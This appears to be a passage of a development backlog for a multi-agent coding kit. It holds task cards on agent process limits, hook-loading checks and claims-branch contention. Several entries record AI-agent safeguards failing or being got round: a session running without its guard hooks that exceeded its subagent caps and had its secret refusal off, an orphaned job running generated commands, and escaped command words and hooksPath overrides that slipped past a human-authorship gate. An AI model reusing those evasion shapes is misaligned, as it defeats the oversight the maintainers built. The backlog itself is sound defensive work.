- **Verify:** `python3 kit/.uak/tests/test_install_removed_kit_skill.py && python3 kit/.uak/tests/test_skill_remove.py`
- **Next step:** line 510 of install.sh: the loop moves into the block and reads the record as `ext_fetch` does

## UAK-435 · The kit's reviewer, runner and security agents carry the limits on the processes they start

- **Type:** docs
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.claude/agents/uak-reviewer.md, kit/.claude/agents/uak-runner.md, kit/.claude/agents/security-reviewer.md, kit/.codex/agents/uak-reviewer.toml, kit/.codex/agents/uak-runner.toml, kit/.codex/agents/security-reviewer.toml, kit/.cursor/agents/uak-reviewer.md, kit/.cursor/agents/uak-runner.md, kit/.cursor/agents/security-reviewer.md, kit/.gemini/agents/uak-reviewer.md, kit/.gemini/agents/uak-runner.md, kit/.gemini/agents/security-reviewer.md, kit/.uak/tests/test_agent_process_limits.py, kit/.uak/tests/timings/test_agent_process_limits.txt
- **Reads:** scripts/gen_harness.py, kit/.uak/docs/ORCHESTRATION.md
- **Test-First:** yes
- **Acceptance:** what was seen (follow-up 119; read on main 0349420e1 on 2026-12-15): on 2026-12-07 a reviewer's orphaned job that ran generated commands made about a million processes an hour for 7 hours and froze the maintainer's machine; kit/.claude/agents/uak-reviewer.md line 21 tells a reviewer to give smoke "a 10-minute timeout (or run it in the background)", and no agent file or kit document says to stop what the agent started or not to execute generated commands, after: the three agent files hold one short section, the same words in each: every command with a time limit; nothing left running when the turn ends (a server the runner starts is stopped before it reports); a generated, fuzzed or mutated command is never executed, the guard is asked about the string (`bash .uak/bin/guard check`); before the report, the agent lists its own processes and stops only those. The reviewer's "(or run it in the background)" goes. The Codex, Cursor and Gemini copies are regenerated with `python3 scripts/gen_harness.py`, the test checks the section in each of the twelve files and that `gen_harness.py --check` passes
- **Tests:** each_agent_file_carries_the_process_limits, no_agent_is_told_to_leave_a_job_running
- **Verify:** `python3 kit/.uak/tests/test_agent_process_limits.py && python3 scripts/gen_harness.py --check`
- **Next step:** step 4 of kit/.claude/agents/uak-reviewer.md

## UAK-436 · CLI.md says that `--json` may follow next, status and digest, what `wt review` does, and how `up` names its tmux session

- **Type:** docs
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** kit/.uak/docs/CLI.md#row:next,#row:status,#row:digest,#row:up,#new:row:wt, kit/.uak/tests/test_docs_v71_rows.py, kit/.uak/tests/timings/test_docs_v71_rows.txt
- **Reads:** kit/.uak/bin/uak, kit/.uak/bin/wt, kit/.uak/bin/up
- **Test-First:** no (documents)
- **Acceptance:** what was seen (follow-ups 62, 74 and 63; read on main 0349420e1 on 2026-12-15): kit/.uak/bin/uak's block `json-after-command` (UAK-302) makes a lone last `--json` the same as `--json` before the command, for next, status and digest only, and CLI.md's rows of those commands do not say it; CLI.md has no row for `wt` and `grep -n "wt review"` finds nothing in CLI.md or WHY.md; `up` turns every byte outside `A-Za-z0-9_-` of the session name into `_` (up line 39), while CLI.md's `up` row says only `.` and `:`, after: the rows say each, in one clause each; the new `wt` row names `wt new`, `wt review ID` and `wt review ID --rm [--drop-untracked]` as kit/.uak/bin/wt has them, the test checks the three facts against the code (the command list of the json block, the `wt` subcommands, the `tr` set of `up`)
- **Tests:** the_json_rows_match_the_block, the_wt_row_names_its_subcommands, the_up_row_says_how_the_name_is_made
- **Verify:** `python3 kit/.uak/tests/test_docs_v71_rows.py`
- **Next step:** CLI.md's row of `next` in the second table

## UAK-437 · The pull request template and AGENTS.md tell an author what the gate writes since UAK-311

- **Type:** docs
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** .github/pull_request_template.md, AGENTS.md#new:block:generated-pages
- **Reads:** .uak/PROJECT.md, kit/.uak/bin/lib/review-merge.sh#rm_regen_declared, scripts/kit_lint.py, scripts/kit_hashes.py
- **Test-First:** no (documents)
- **Acceptance:** what was seen (follow-up 92; read on main 0349420e1 on 2026-12-15): .github/pull_request_template.md line 2 asks whether the two scripts were run (read: "`kit_lint.py` and `kit_hashes.py` run: <yes>"), while AGENTS.md line 10 says never to commit known-files.txt (the gate writes it, UAK-311); AGENTS.md line 9 says a task "regenerates and commits the page" (dash.html, setup.html), which `.uak/PROJECT.md` declares `Generated:` and the gate regenerates on every merge, after: the template asks for the lint only (read: scripts/kit_lint.py) and says the gate writes known-files.txt; the bullet of AGENTS.md, moved into the block `generated-pages`, says what an author does with a page and what the gate does, as `rm_regen_declared` does it (the author reads it and states it)
- **Tests:** none (documents)
- **Verify:** `python3 scripts/kit_lint.py`
- **Next step:** line 2 of .github/pull_request_template.md

## UAK-438 · The two jobs that failed in the v7.0.0 release run with no test failing are explained

- **Type:** test
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** -
- **Paths:** kit/.uak/tests/test_hook_session_start_clones.py, kit/.uak/tests/timings/test_hook_session_start_clones.txt, kit/.uak/tests/timings/test_setup_planning.txt
- **Reads:** .github/workflows/test.yml, scripts/ci_timings.py, scripts/ci_shards.py
- **Test-First:** no (a finding and numbers; a test only if the cause is in the kit)
- **Acceptance:** what was seen (run 49635451597, full matrix on the release branch, 2026-12-15): `windows (20)` ended with process exit code 2304 in the middle of `test_hook_session_start_clones`, no case reported as failed; `suite (macos-latest, 3)` took 845 s against 441 s in its table and `test_setup_planning` was cut at the job's bound. Windows passed when run again. The same family as the Windows exit 3840 seen in v7.0, after: the pull request says, from the job logs of that run and of five green runs of main, what ended the Windows process (the kit, the test, or the runner) and whether the macOS job was a slow runner or a file that grew; if the cause is in the kit or the test it is fixed with a case that fails before; if it is the runner, the two timing files are written from green runs of main so that one slow runner does not cut the file, and the pull request says so in one line, no CI cap in `.github/workflows/test.yml` changes (those are the human's)
- **Tests:** kit/.uak/tests/test_hook_session_start_clones.py
- **Verify:** `python3 kit/.uak/tests/test_hook_session_start_clones.py && python3 kit/.uak/tests/test_ci_timings.py`
- **Next step:** `gh api repos/JoahanMorales/upiixia-agentic-kit/actions/runs/49635451597/jobs --paginate -q '.jobs[]|select(.conclusion!="success")|.id'`

## Already fixed on main

Each was looked for on main 0349420e1 on 2026-12-15. "Harvest" is a black-box note; a number is a follow-up of the reviews.
- Harvest, no push credentials found only at the first claim: doctor's `git push --dry-run` check (308cb4385) is step 3 of `uak start`; the claim's error names `gh auth setup-git`.
- Harvest, the project's CI failing for a missing uv: kit/.github/workflows/uak.yml installs uv, Node, Java and Go (00840700e); UAK-338 drops them for an adopted project.
- Harvest, a Verify that negates `rg` passing without rg: lint's `verify_negates_rg` (2ac79d118).
- Harvest, the gate's reason with no product smoke: it names init-smoke since UAK-261 (2ca58fdbf); what stays for adoption is UAK-337.
- Harvest, `tokens --publish` "no claims branch" (7 lines): UAK-262 (cbcb329b3); the later notes are the network.
- Harvest, `uak lint` not finishing on Git Bash with 134 tasks: UAK-268 (67b91ead1) and UAK-319 (54a71984c).
- Harvest, a kit test installed without `test_hack` failing `smoke --affected`: UAK-267 (7d802528e).
- Harvest, `design pick` on Python 3.9 (`write_text(newline=)`): UAK-266 (439bd842e).
- Harvest, Swift tests not recognized and a Swift build failure taken for a red: UAK-256 (bbfabf0ed) and UAK-297 (2c847c8ab).
- Harvest, `uak clock` on Git Bash with an IANA zone: UAK-296 (09cb8c323).
- Harvest, "Task-Base not available" after a rewritten base: UAK-261 (ecfeacec9).
- Harvest, review checkouts made by hand with `git worktree add`: UAK-270 (f9ddb1763), `wt review ID` and `--rm`.
- Harvest, `done` asking for 1280.png in an iPhone-only app: UAK-257 (0db49e562), `UI-Widths`.
- Harvest, `memory.sh line 140: out: unbound variable`: UAK-308 (efef6fa9b).
- Harvest, no command to remove an external skill: UAK-269 (b7147c45e), `uak skill remove`.
- Harvest, PROTOCOL.md "Merged outside uak" against `integrate`: UAK-260 (7bde7cf83) and UAK-287 (f22d3db21).
- Harvest, `integrate` "changes no task file (squash merge …)": UAK-260's `integrated_outside_check`.
- Harvest, the design critic missing as a subagent type: the documented fallback of v6.5 (done names the prompt file).
- Harvest, harness and model not recorded: UAK-275 (ae9ed106f) says once how to give UAK_HARNESS and UAK_MODEL.
- A (a human's record of unreviewed work, the review after the merge): UAK-287 to UAK-290.
- B (locks on `mkdir`): UAK-291 to UAK-293, lib/lock.sh.
- C (the approval condition, `land` in the guard's question, `UAK_KEEP_AI_LINE` from an agent): UAK-294 and UAK-295.
- D (the form refuses what the clock tells the person to type): UAK-296; the intake's part is UAK-390.
- E (every `local` with a first value, one `set -u` test): UAK-306 to UAK-309.
- F, I8 and I17 (singular and acronym test names, the loop's copy): UAK-297 and UAK-318.
- G (installer links, hard links, FIFO, loop, unwritable folder): UAK-298.
- H1 to H12: UAK-299 to UAK-305, UAK-310 and UAK-296; H7 (doctor's lines in Spanish): workspace.js `NOTES`.
- I1 UAK-312, I2 (a, b, c, e) UAK-314, I4 UAK-315, I5 UAK-287, I9 UAK-313, I11 UAK-311, I12 UAK-319, I13 UAK-320, I19 UAK-317.
- I7 (smoke "coordination verified" with tests left out): UAK-267, `PACKAGE_UNVERIFIED`.
- 22 (test_agents_lock_race and test_integrate_outside_truth on macOS): UAK-315 and UAK-316.
- 33 (Windows runs 3 of 8 boards of test_integrate_outside_truth): UAK-316 split the file.
- 34 and 59 (`live_url_link_is_shown_when_set` on Windows): UAK-321 (a947a6645); it passed in three Windows jobs since.
- 37 (`noPath` and `without_paths`): on main, as the item says.
- 58 (gate reasons that carry outside text): UAK-323 and UAK-328, `rm_reason_text`.
- 65 (the AI-trailer gate read the raw command; a command over 2 MiB): UAK-322.
- 74, 91 and the first forms of 107 (escaped command words): UAK-325.
- 84, 107's `env UAK_HUM\AN=1`, 86's false positive `grep -c UAK_HUMAN= f`: UAK-326.
- 86's `core.hooksPath` part and 105 (`git -c core.hooksPath=…`): UAK-327.
- 98, 99 and 106's "(log" (raw text in the gate's sentences): UAK-328.
- 112's `LAND_WHY`: shown only through `land_clean` (UAK-276).
- 75's last point (UAK-280's private `oneline`): brief cleans through `uak_show` (UAK-313).
- 113's test_setup_zone_posix: 6cc35b8c3; the audit of the other tests is UAK-428.
- 70's docs-only commits: the `docs` tier of test.yml (UAK-273).

## Left out

One line each: why it is not a task here.
- Harvest, a task that adds `smoke-project` in a project that was not adopted goes to the human (2026-12-12): no part made a task; to verify for the next plan.
- Harvest, `uak lint` and `plan --check` pass a lock file with no OWNERS row, refused only at the claim (2026-12-12): no part made a task; UAK-336's map gives the row in an adopted project.
- Harvest, Plan-Channel main with a solo agent who cannot claim until a human merges the backlog (2026-12-02, 12-07): an adopted project uses `claims` (UAK-336); the plain case has no task.
- Harvest, a Verify that needs a tool doctor does not list (`xcodebuild`, `xcodegen`; 2026-11-29): no part made a task.
- Harvest, init-smoke's provenance file missing from the skeleton task's Paths: no part made a task.
- Harvest, `smoke --affected` on a machine without node: no part made a task.
- The installer's `--help` does not name `--adopt`: UAK-335 prints its own usage on `--adopt --help`; the line can go later into the block `usage` UAK-402 makes.
- Issues from GitLab, Linear or Jira: only GitHub's `gh` is read (UAK-341); a two-way sync stays a roadmap idea.
- Harvest, a task with two handed-in dependencies cannot start ahead: UAK-227 reads one `Ahead-On`; a protocol change (Decisions).
- Harvest, Devin not detected as a harness: nobody has seen which variable Devin sets, and none is invented (Decisions).
- Harvest, the gate's lint failing on an AGENTS.md a build step rewrote: main's gate runs no `uak lint`; one note.
- Harvest, `design shoot` and reduced motion: the capture catches animation on purpose; the 390 page past 4,000 px was not reproduced.
- Harvest, Subagents-Per-Session reached in long sessions: a cap the human sets, and the refusal names it.
- Harvest, `plan --amend` saying a published task is not in the backlog (v6.6): not reproduced; amend reads `backlog_canonical`.
- Harvest, `wt pr` printing the compare URL after `gh pr create` worked (v6.7): low value for its cost in `wt`.
- Harvest, a screen that needs a line in another task's root view, a contract test outside Paths: one note each, no defect on main.
- Harvest, not the kit: network errors, refusals that did their job, "Tests only grow", design-lint, `git worktree add` lines with no context, one-off errors.
- H10 (`claim_way_out` and the amend): the note says nothing more is needed.
- I3, the 5,000-character value: in UAK-391.
- I10: `uak status` writes to claims on purpose (the deadline reconcile); `timeline`'s `__pycache__` is never installed.
- I14 and I20, the rest: exit 3 is a contract; Windows SKIPs by design; two points not reproducible.
- 23, this repository runs no tokens hook: whether it runs the kit's Claude Code hooks is the maintainer's (Decisions).
- 31, ledger's `other` for a bare command: what a shell with no harness sign is; the noclobber race test is UAK-393.
- 36: busybox awk is not a CI target; the BSD awk part was fixed in UAK-313.
- 38, the rest: the 400-character cut was not found; the TZDIR file is unconfirmed on macOS; Windows 169 s is within 175.
- 39 (UAK-318's follow-ups): design choices with no harm seen.
- 40 and 73's first point: the `SCOPE?` hint never naming `uak extend`, wording.
- 42: kit/.uak/bin/uak is 316 lines of 330; `--json` after the command is UAK-436.
- 44, the rest: no failure seen; I2 (f), the JSON keys in CLI.md's row `next`: UAK-436 says only where `--json` may stand, so it has no task.
- 45, the rest: a settings file nested 100,000 deep not tried; a project's own hooks are not asked for commit-msg on purpose.
- 46, a repeated Verify or Reads in one section: no failure seen; its timing is UAK-386.
- 47, the rest: the CI check's "could not list the commits" branch has no test; a body over 128 KB fails closed.
- 48, the silent drop of about 51 s: older than UAK-271, and needs a network to show.
- 52, the rest: a backtick pair in a PR title is the forge's rendering; the LOOP-guard text not reproduced offline.
- 53: test_agents_lock_race took 178 s on Windows (entry 231); the `--jobs 2` order is cosmetic.
- 55: which files the red-main issue names needs the forge's history; the timing part is UAK-386's way.
- 56: `merge ID NAME` keeps the reviewer tail on purpose.
- 57, the rest: test_owner_conflicts_once on Windows is UAK-409.
- 58, the rest: keeping only known way-out shapes is a design decision; BSD sed and Git Bash C1 cleaning not tried.
- 60: a line for the maintainer's own reviewer brief, not the kit.
- 61's second half: a reused PID under Git Bash blocks the read cache while it lives; the wait is bounded.
- 63: `up`'s refusal words and window tidying; its timing entries are on the safe side.
- 64: an edited leftover kit test and 300 leftovers: rare.
- 67: rare installer words; a settings link outside the project stays the human's decision.
- 68's timing rows and example database URLs: the human's call.
- 69's second half (`normalize_paths` and the overlap rule cut from backlog.sh as text): the code of follow-up 57, UAK-398.
- 70: cancelling superseded runs of main: the human's decision.
- 72's other points: a fixture's second root commit costs little after UAK-405; the 10 s answer on Windows is unknown (UAK-427).
- 73's other points: a stale comment in tokens; `review --verdict approve` on a CLAIMED task (marked CHECK): cannot tell from reading.
- 76: nothing left (UAK-419).
- 79: two test cases for code that is right; `land` without UAK_REMOTE, as integrate's.
- 80: the `mkdir` lint is syntactic by design; the mixed-version `at` file is a design choice.
- 81: rare words (a symlinked lock path, the `chmod` hint, an edited kit skill's last file).
- 82's other points: bb's `SECRET_RE` outside test_secret_lists_agree, a split address; the Reviewed-After-Merge readers: engine features for the human.
- 83's other points: small words, an empty `-wt` folder; `$BASE` in reasons is the human's configuration.
- 85: bb's bare token in a URL's user part, a password with `/` or a tab; `brief` without untrusted.sh; a timing entry.
- 86's rest: `gh pr create --body "$(cat f)"` and `gh api -f body=`: CI reads the pull request's text.
- 87's test_setup_prepare at 308 to 319 s on Windows: a timing matter, not measured here.
- 90, 90b, 90c: rules for the orchestrator, not kit code.
- 92: UAK-289's test gaps where the code is right; `${#cmd}` as bytes or characters for the 2 MiB bound.
- 93: the smoke line about the merge gate under Merge-Engine ci: cannot tell from reading which words are untrue.
- 95: UAK-317's test gaps; the code is right.
- 96: a test's tokenizer, `local rd_files=()` on Bash 3.2 (the macOS job runs it), a history row of WHY.md.
- 97: a refused regeneration leaving the gate's clone dirty needs a gate run; the second scan's missing test.
- 100's rest and 101: approved-ancestor records, the EXTRA_ENGINE table, amending a task in REVIEW: engine decisions for the human.
- 104: publishing token totals on a timer or from the dashboard watcher: a design choice for the human.
- 107's rest and 111's false refusals: loosening them widens what passes; a NUL in a word cannot be held; a 1 MB input fails open in Claude Code.
- 108's Windows case count, 109's docstring date and the Windows taskkill path, 115's small points: details.
- 117's rest: forked Codex sessions, `codex_env` and a stale `uak-harness`, `cache_write_input_tokens`, a Windows accent path.
- 118c and d: Windows covering the short path; two mutation survivors that open no hole.
- 120's sentences: doctor (line 107) and workspace.js (line 1689) advise `git config --unset core.hooksPath`: UAK-330 holds both; `doctor --fix` and husky is a decision.
- 121e: guidance for Codex sessions is UAK-333's subject.

## Decisions for the human

Each place where a task assumes a choice or leaves it to the human, and what the join of the four parts found.
- UAK-335 relies on Claude Code reading `.claude/CLAUDE.md` beside a team's root CLAUDE.md (cited from the memory page on the day); if not, the import line becomes one more proposal.
- UAK-339 keeps the AI co-author rule of commit-msg and pre-push for the team's human commits outside the pilot: whether it should bind them is the maintainer's.
- UAK-353 quotes Cursor's attribution setting only if Cursor's documentation names it on the day; UAK-407 was drafted offline and reads Claude Code's hooks page on the day for `suppressOriginalPrompt`; UAK-379 implements the permissions page's matching rule in its test.
- UAK-378: whether Claude Code joins quotes before it matches a settings pattern is not documented (unverified); the rule asks only for the split spelling.
- UAK-379 removes allow entries (`git remote -v`, sprint's two `curl` lines): those commands ask where they did not; the hand-in lists them.
- Choices left to the author, said in the hand-in: UAK-384 may cut Windows rounds instead of splitting; UAK-392 runs git in the C locale or reads the Spanish words; UAK-425 asks for kit/.uak/bin/smoke if the cause is there (UAK-360 holds a block of it).
- UAK-414: until it is merged nobody runs `e2e --forge`.
- A task with two handed-in dependencies (UAK-227 reads one `Ahead-On`): changing the protocol is the maintainer's.
- Devin as a harness: a task of one hour once someone pastes `env | cut -d= -f1` from a Devin session.
- Whether the kit's own repository runs the kit's Claude Code hooks (follow-up 23).
- Design decisions left out above: `uak status` writing to claims (I10), way-out shapes (58), a settings link outside the project (67), example database URLs (68), cancelling superseded main runs (70), engine features and decisions (82, 100, 101), token totals on a timer (104), `doctor --fix` and husky (120).
- From the join: kit/.uak/bin/uak may hold 330 lines (test_v511.py) and has 316; UAK-354, UAK-387 and UAK-418 each add lines to it, so the last of the three may have to make room.
- From the join: UAK-423 changes the spans of kit files, so until UAK-382 lands, test_region_claims.py's hand-measured counts may move; the human may order UAK-423 after UAK-382.
- From the join: six harvest items fell between Parts A and B (each said the other part had them); they are the first six lines of "Left out".
## UAK-440 · A Claude Code session that did not load the project's hooks is told so at its first uak command

- **Type:** bug
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/guard#new:block:hooks-beat, kit/.uak/bin/uak-coordination#coord_who,#new:coord_hooks_check, kit/.uak/docs/WHY.md#new:row:UAK-440, kit/.uak/tests/test_hooks_not_loaded.py, kit/.uak/tests/timings/test_hooks_not_loaded.txt
- **Reads:** kit/.uak/settings/settings.sprint.json, kit/.uak/bin/hook, kit/.uak/bin/bb, kit/.uak/bin/lib/ledger.sh
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `grep -ln "SessionStart\|PreToolUse" -r kit/.claude kit/.uak/settings` lists only the two read files `settings.sprint.json` and read `settings.marathon.json`, the files the installer turns into the project's `.claude/settings.json`; every hook there runs `bash "$CLAUDE_PROJECT_DIR/.uak/bin/guard" …`. A session started in another folder (the home folder) and then moved into the project by `cd` loads none of them. `grep -rn "hooks did not load\|uak-guard" kit/.uak/bin` finds nothing: no command notices. The autopsy of the largest project: its orchestrating session was started in the home folder; its 18,224-line transcript has no guard output; it launched 169 subagents against `Subagents-Per-Session: 80` and about 28 at once against `Subagent-Hard-Cap: 12`, and the secret-read refusal was off while a real `.env` was linked into every worktree, after: the new top-level block of guard, before its dispatch, writes the time to `uak-hooks-beat` in the worktree's git dir on every `bash`, `agent` and `prompt` call (one builtin `printf`, no process; a write that fails is silent and changes no verdict), `coord_hooks_check`, called from `coord_who` once per process, runs only when `CLAUDECODE` is set and `UAK_HARNESS` is unset or `claude-code`: when the beat of this worktree's git dir is missing or older than 120 s, the command prints once to stderr "This Claude Code session did not load the project's hooks (it was started outside the project folder, or hooks are off): the guard, the subagent caps and the secret refusals are not running. Close it and start Claude Code in PROJECT_ROOT." and adds one black-box line of kind friction (`bb add`); the same worktree says it again after 30 min, not on every command. The command itself goes on: nothing is refused, outside Claude Code (no `CLAUDECODE`), under another harness, and with `UAK_BLACKBOX=off` (no black-box line, the warning still prints) nothing else changes; the check forks no process when the beat is fresh, the test runs uak with `CLAUDECODE=1` in a throwaway project: no beat file gives the warning and one black-box line; a beat written by running the guard as its PreToolUse hook does (a JSON payload on stdin) gives none; a beat 121 s old gives the warning; without `CLAUDECODE` nothing is printed, WHY.md gets the row UAK-440 with the incident
- **Tests:** a_session_without_hooks_is_told_once, a_guard_beat_silences_it, an_old_beat_warns_again, other_harnesses_hear_nothing, the_warning_is_in_the_black_box
- **Verify:** `python3 kit/.uak/tests/test_hooks_not_loaded.py`
- **Next step:** `coord_who` in kit/.uak/bin/uak-coordination (it already finds `coord_gd`, the worktree's git dir, with builtins)

## UAK-441 · A write to claims says each attempt and stops cleanly before the harness's time limit, with the command to run again

- **Type:** bug
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/tx.sh#transaction, kit/.uak/docs/CLI.md#new:row:UAK_TX_SECONDS, kit/.uak/docs/WHY.md#new:row:UAK-441, kit/.uak/tests/test_tx_time_budget.py, kit/.uak/tests/timings/test_tx_time_budget.txt
- **Reads:** kit/.uak/bin/lib/core.sh, kit/.uak/bin/lib/review-merge.sh#rm_coord_update, kit/.uak/tests/test_hack.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `sed -n 329,339p kit/.uak/bin/lib/tx.sh`: on a rejected push the loop prints `RETRY $CMD $ID | remote contention; refetch and revalidate`, sleeps a jittered 0.05 to 4 s and starts a fresh clone; it gives up only at `${UAK_MAX_ATTEMPTS:-30}` attempts (line 333), whatever the time spent. Nothing bounds the call's wall time. The autopsy's ledger rows of the largest project: 25 commands ended with exit 130 or 143 at 59, 119, 199, 299 and 301 s (the harnesses' limits), a `done` after 1,215 s and a merge "Process interrupted; needs revalidation"; 11 commands failed after 30 attempts and 650 to 2,559 s each, 16,912 s in all; one attempt on a Windows laptop cost 30 to 85 s, after: the loop reads a budget, `UAK_TX_SECONDS` (whole seconds; default 100 when `CLAUDECODE`, a Codex variable or `UAK_HARNESS` is set, else no budget); before a new attempt, when the time since the command began plus the last attempt's duration would pass the budget, it stops: nothing is pushed, the clone is removed, exit 75, and one line "RETRY-LATER $CMD $ID | N attempts in S s, the claims branch moved under each one; nothing was written. Run the same command again: bash .uak/bin/uak …" with the command as given (arguments quoted by `printf %q`, values cleaned by the one cleaner), each RETRY line says the attempt number and the seconds spent: `RETRY claim HACK-001 | attempt 4, 37 s | remote contention; refetch and revalidate`, an attempt that started always finishes (the budget is read only between attempts), so a machine whose single attempt is longer than the budget still makes one attempt per call; `UAK_MAX_ATTEMPTS` keeps its meaning; a budget of 0 means none, the merge gate's own queue loop (`rm_coord_update`) is not changed here: the gate keeps its lease and renewer, the test runs two writers on a local bare remote where a stand-in pushes to claims after every fetch: with `UAK_TX_SECONDS=3` the writer stops with exit 75, the line and a command that, run again once the stand-in stops, succeeds; without a budget it ends at `UAK_MAX_ATTEMPTS` as before; the RETRY lines carry attempt and seconds
- **Tests:** a_budget_stops_between_attempts, nothing_is_written_when_it_stops, the_command_to_run_again_is_printed, retry_lines_say_attempt_and_seconds, no_budget_outside_a_harness
- **Verify:** `python3 kit/.uak/tests/test_tx_time_budget.py`
- **Next step:** `transaction` in kit/.uak/bin/lib/tx.sh, the block after `[ "${QUIET:-no}" = yes ] || say "RETRY …"`

## UAK-442 · `uak inbox` keeps its read mark on the machine and publishes it with the agent's next write

- **Type:** feature
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/messages.sh#msg_ack_mutate, kit/.uak/bin/lib/tx.sh#mutate, kit/.uak/tests/test_inbox_mark_local.py, kit/.uak/tests/timings/test_inbox_mark_local.txt
- **Reads:** kit/.uak/bin/lib/messages.sh#msg_seen_all,#msg_inbox_run, kit/.uak/bin/lib/commands.tsv
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `msg_ack_mutate` writes `inbox/read/$AGENT.md` in the claims clone (messages.sh:442), so every `uak inbox` that reads a new message is one push to claims. In the largest project's claims history (`awk` over the subjects of `git log origin/claims`, 1,309 commits): 70 commits are `uak: inbox`, each one moving the ref that claims, hand-ins and verdicts must win, after: `uak inbox` writes the mark to `uak-inbox-read/AGENT` in the main checkout's git dir and makes no claims commit; what it shows and the "unread" count on this machine read that file first, the next transaction of the same identity on that machine (any command that pushes to claims) carries the mark into `inbox/read/AGENT.md` in its own commit, when the local mark is newer; a mark older than the one on claims is never written, presence (`msg_seen_all`) still counts the identity's other writes; the CLI row of `inbox` says the read mark reaches claims with the next write, the test: three `uak inbox` calls make no claims commit; a `heartbeat` afterwards carries the newest mark; another machine's clone reads it after that; a mark on claims newer than the local one is kept
- **Tests:** inbox_makes_no_claims_commit, the_next_write_carries_the_mark, an_older_mark_never_overwrites, this_machine_reads_its_own_mark
- **Verify:** `python3 kit/.uak/tests/test_inbox_mark_local.py`
- **Next step:** `msg_ack_mutate` in kit/.uak/bin/lib/messages.sh (line 441 builds the file); `mutate` in lib/tx.sh for the carry

## UAK-443 · The black box, the ledger rows and the token rows go to a branch of their own, so they never move the claims branch

- **Type:** feature
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** UAK-352 (it changes `bb#publish` and `tokens#publish_rows` first: the signer identity)
- **Paths:** kit/.uak/bin/bb#publish, kit/.uak/bin/tokens#publish_rows, kit/.uak/docs/CLI.md#new:row:claims-box, kit/.uak/tests/test_box_branch_writers.py, kit/.uak/tests/timings/test_box_branch_writers.txt
- **Reads:** kit/.uak/bin/lib/tx.sh#fresh_state, kit/.uak/bin/hook#bb_flush_job
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): bb pushes `blackbox/DAY-MACHINE.md` and `metrics/DAY-MACHINE.tsv` with its own `git push -q origin HEAD:refs/heads/claims` (bb:133), and tokens pushes `tokens/MACHINE.md` the same way (tokens:283). In the largest project's claims history: 142 `blackbox` commits and 17 `tokens` commits of 1,309, 159 pushes that moved the ref every claim, hand-in and verdict had to win, after: both publish to the branch `claims-box` (same paths, same files, one file per machine and day as today), created as an orphan when missing; a push to it retries as it does today; nothing they write goes to `claims` any more, a machine that cannot push to `claims-box` (a protected or refused ref) says so in the same words as today's failed publish, naming the branch, the CLI table gets a row `claims-box`: what lives there and that it is never needed to coordinate, the test publishes black-box lines and token rows from two clones to a local bare remote: `git log origin/claims` gains no commit; `origin/claims-box` holds both machines' files; a second publish of the same day replaces its file as before
- **Tests:** the_black_box_goes_to_claims_box, token_rows_go_to_claims_box, claims_gains_no_commit, a_missing_box_branch_is_created
- **Verify:** `python3 kit/.uak/tests/test_box_branch_writers.py`
- **Next step:** `publish` in kit/.uak/bin/bb, the fetch and push of `refs/heads/claims`

## UAK-444 · The dashboard's reader, the digest and the harvest read the black box, the ledger rows and the token rows from claims-box and from claims

- **Type:** feature
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/dash.py#snapshot, kit/.uak/bin/lib/status.sh#digest_run, scripts/blackbox_harvest.py#kit_lines, kit/.uak/tests/test_box_branch_readers.py, kit/.uak/tests/timings/test_box_branch_readers.txt
- **Reads:** kit/.uak/bin/lib/metrics.py, kit/.uak/bin/autopsy, kit/.uak/bin/tokens
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `grep -rln "blackbox/\|tokens/"` lists the readers: `dash.py` `snapshot` (which metrics, timeline and autopsy use), `stats` (fetches `claims` and reads `blackbox/*.md` and `tokens/*.md`), `garden` (`git ls-tree … -- blackbox/` on claims), `status.sh` (the digest's token line reads `$TX/tokens`) and `scripts/blackbox_harvest.py` (`contents(repo, "blackbox", "claims")`). All read the claims branch only, after: these three read `blackbox/`, `metrics/` and `tokens/` from `claims-box` when that branch exists, and from `claims` too (`stats` and `garden` are UAK-469) (older events stay there): the files of both are joined, the newer file wins when one machine and day is on both; a missing `claims-box` is no error, `dash.snapshot` lays the claims-box files into the snapshot folder it already makes, so the read metrics, timeline and autopsy need no change; `digest_run` fetches `claims-box` only for its token line, in the same fetch, the harvest script reads both branches of a repository, the test builds a bare remote whose claims branch holds day 1 and whose claims-box holds day 2 (made by hand, so it does not wait for UAK-443) and checks the read `uak metrics --json` (through `dash.snapshot`), the digest's token line and the harvest's `kit_lines` (with a stand-in for `gh`) each count both days
- **Tests:** dash_snapshot_joins_both_branches, digest_tokens_read_both, harvest_reads_both, no_box_branch_is_no_error
- **Verify:** `python3 kit/.uak/tests/test_box_branch_readers.py`
- **Next step:** `snapshot` in kit/.uak/bin/lib/dash.py, where the claims tree is extracted

## UAK-445 · A merge that finds the queue free takes it and the lock in one claims commit

- **Type:** feature
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/review-merge.sh#merge_run_gate,#rm_coord_mutate, kit/.uak/tests/test_merge_one_commit_less.py, kit/.uak/tests/timings/test_merge_one_commit_less.txt
- **Reads:** kit/.uak/bin/lib/review-merge.sh#rm_coord_update,#merge_tick_lock, kit/.uak/tests/test_land.py
- **Test-First:** yes
